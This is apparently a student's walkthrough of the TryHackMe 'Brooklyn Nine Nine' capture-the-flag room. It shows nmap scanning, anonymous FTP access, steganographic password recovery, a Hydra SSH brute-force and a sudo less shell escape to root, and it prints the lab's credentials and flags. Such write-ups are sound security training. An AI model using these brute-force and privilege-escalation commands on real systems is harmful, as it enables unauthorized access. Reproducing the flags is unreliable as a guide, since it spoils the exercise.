# TryHackMe: Brooklyn Nine Nine Walkthrough

## Target

- Challenge : Brooklyn Nine Nine (TryHackMe (https://tryhackme.com/room/))
- Target IP: 10.48.166.183
- Attacking machine: Kali Linux

## Methodology

1. Enumerate open ports and services with nmap.
2. Enumerate anonymous FTP access and pull down any available files.
3. Inspect retrieved files for hidden clues using steganography tools.
4. Use discovered credentials/wordlist attack to get a valid SSH login.
5. Enumerate the user's privileges (sudo -l) and abuse a misconfigured binary to escalate to root.
6. Capture the user and root flags.

---

## Step 1 — Nmap Scan

Ran an aggressive scan against the target to identify open ports, services, and versions:

```
nmap -A 10.48.166.183
```

Results:

| Port | State | Service | Version |
|------|-------|---------|---------|
| 21/tcp | open | ftp | vsftpd 3.0.3 |
| 22/tcp | open | ssh | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 |
| 80/tcp | open | http | Apache httpd 2.4.29 (Ubuntu) |

Key finding: **Anonymous FTP login is allowed** (`ftp-anon: Anonymous FTP login allowed (FTP code 230)`), and the FTP listing showed a file called `note_to_jake.txt`.

![Nmap scan](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/a93e580c10c850e4531bf6066972b1557206e7c9/nmap%20scan%20output.png)

---

## Step 2 — Anonymous FTP Access

Connected to the FTP service using anonymous credentials:

```
ftp 10.48.166.183
Name: anonymous
Password: (blank)
```

Login was successful (`230 Login successful`). Listed the directory and downloaded the note:

```
ftp> ls
-rw-r--r--   1 0        0             119 May 17  2020 note_to_jake.txt
ftp> get note_to_jake.txt
```

![FTP anonymous login](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/9cddab90d52fcade6d9968b91154c7a332790829/FTP%20anonymous%20login.png)

![FTP directory listing and file transfer](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/FTP%20directory%20listing%20and%20file%20transfer.png
)

---

## Step 3 — Reading the Note

```
cat note_to_jake.txt
```

**Contents :** A message from Amy warning Jake that his password is too weak and that Holt will be upset if someone hacks into the nine nine hinting at an in Brooklyn 99 theme and that credentials or clues are hidden elsewhere.

![note_to_jake.txt contents](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/note_to_jake.txt%20contents.png
)

---

## Step 4 — Web Enumeration & Steganography

Browsing to http://10.48.166.183 revealed a webpage with a Brooklyn Nine-Nine poster image as a full-page background. Viewing the page source included an HTML comment:

```html
<!-- Have you ever heard of steganography? -->
```

This was a direct hint to extract hidden data from the image brooklyn99.jpg.

![Brooklyn Nine-Nine poster on web page](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Brooklyn%20Nine-Nine%20poster%20on%20web%20page.png
)

![Page source comment hinting at steganography](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Page%20source%20comment%20hinting%20at%20steganography.png
)

### Extracting Hidden Data

Used StegSeek to crack the embedded data which is steganographic inside the image using the rockyou wordlist approach built into the tool:

```
stegseek brooklyn99.jpg
```

Result:

```
[i] Found passphrase: "admin"
[i] Original filename: "note.txt"
[i] Extracting to "brooklyn99.jpg.out"
```

Reading the extracted file:

```
cat brooklyn99.jpg.out
```

Contents:
```
Holts Password:
fluffydog12@ninenine
```

![StegSeek extraction output](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/StegSeek%20extraction%20output.png
)

![Recovered Holt password file](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Recovered%20Holt%20password%20file.png
)

---

## Step 5 — Brute-Forcing SSH Credentials (Jake)

With the username jake already hinted at in the note, used Hydra with the `rockyou.txt` wordlist to brute-force the SSH password for jake:

```
hydra -l jake -P /usr/share/wordlists/rockyou.txt 10.48.166.183 ssh
```

Result:

```
[22][ssh] host: 10.48.166.183   login: jake   password: 987654321
1 of 1 target successfully completed, 1 valid password found
```

![Hydra output with cracked SSH credentials](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Hydra%20output%20with%20cracked%20SSH%20credentials.png
)

---

## Step 6 — Initial Access via SSH

Logged in via SSH using the cracked credentials:

```
ssh jake@10.48.166.183
Password: 987654321
```

Verified access:

```
jake@brookly_nine_nine:~$ whoami
jake
```

![Successful SSH login as jake](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Successful%20SSH%20login%20as%20jake.png
)

---

## Step 7 — User Flag

Enumerated other home directories:

```
jake@brookly_nine_nine:~$ cd ..
jake@brookly_nine_nine:/home$ ls
amy  holt  jake
jake@brookly_nine_nine:/home$ cd holt
jake@brookly_nine_nine:/home/holt$ ls
nano.save  user.txt
jake@brookly_nine_nine:/home/holt$ cat user.txt
ee11cbb19052e40b07aac0ca060c23ee
```

User flag: `ee11cbb19052e40b07aac0ca060c23ee`

![user.txt flag retrieval](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/user.txt%20flag%20retrieval.png
)

---

## Step 8 — Privilege Escalation

Attempted to access root directly — denied as expected:

```
jake@brookly_nine_nine:/$ cd root
-bash: cd: root: Permission denied
```

Checked sudo privileges for the current user:

```
jake@brookly_nine_nine:/$ sudo -l
```

Result:

```
User jake may run the following commands on brookly_nine_nine:
    (ALL) NOPASSWD: /usr/bin/less
```

jake can run /usr/bin/less as root with no password required. According to GTFOBins, less can be abused to spawn a shell, since it supports running shell commands while paging through a file.

### Exploitation

Opened a file with less via sudo then from within the pager used the ! command to drop into a shell:

```
!/bin/sh
```

This spawned a root shell.

![Permission denied accessing /root](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Permission%20denied%20accessing%20root.png
)

![sudo -l output showing NOPASSWD on /usr/bin/less](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/sudo%20-l%20output.png
)

![GTFOBins exploitation via less to spawn a root shell](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/gtobins.png
)

---

## Step 9 — Root Flag

Confirmed root access and retrieved the final flag:

```
# whoami
root
# cd /root
# ls
root.txt
# cat root.txt
```

Contents:

```
-- Creator : Fsociety2006 --
Congratulations in rooting Brooklyn Nine Nine
Here is the flag: 63a9f0ea7bb98050796b649e85481845

Enjoy!!
```

Root flag: 63a9f0ea7bb98050796b649e85481845

![Root shell and root.txt flag](https://github.com/Piqapiqapqa/Lab-5---TryHackMe-challenge/blob/35621af69ae0c68f59fa331a52a7e4725f3bc364/Root%20shell%20and%20root.txt%20flag.png
)

---

## Summary

| Stage | Technique |
|-------|-----------|
| Reconnaissance | nmap -A service/version scan |
| Initial foothold | Anonymous FTP + steganography (StegSeek) to recover credentials |
| Credential access | Hydra brute-force of SSH password for jake |
| User access | SSH login as jake |
| Privilege escalation | Misconfigured sudo NOPASSWD rule on /usr/bin/less (GTFOBins shell escape) |
| Impact | Full root compromise, both user and root flags captured |

Flags:
- User: ee11cbb19052e40b07aac0ca060c23ee
- Root: 63a9f0ea7bb98050796b649e85481845

---

## References

- Nandana Ajilal, ["Brooklyn Nine Nine Walkthrough, From Enumeration to Root (TryHackMe)"](https://medium.com/@nandanaajilal/brooklyn-nine-nine-walkthrough-from-enumeration-to-root-tryhackme-by-nandana-ajilal-e45d07c38f51 is used as a reference while working through this challenge.
- GTFOBins
- [TryHackMe](https://tryhackme.com/) — Brooklyn Nine Nine room
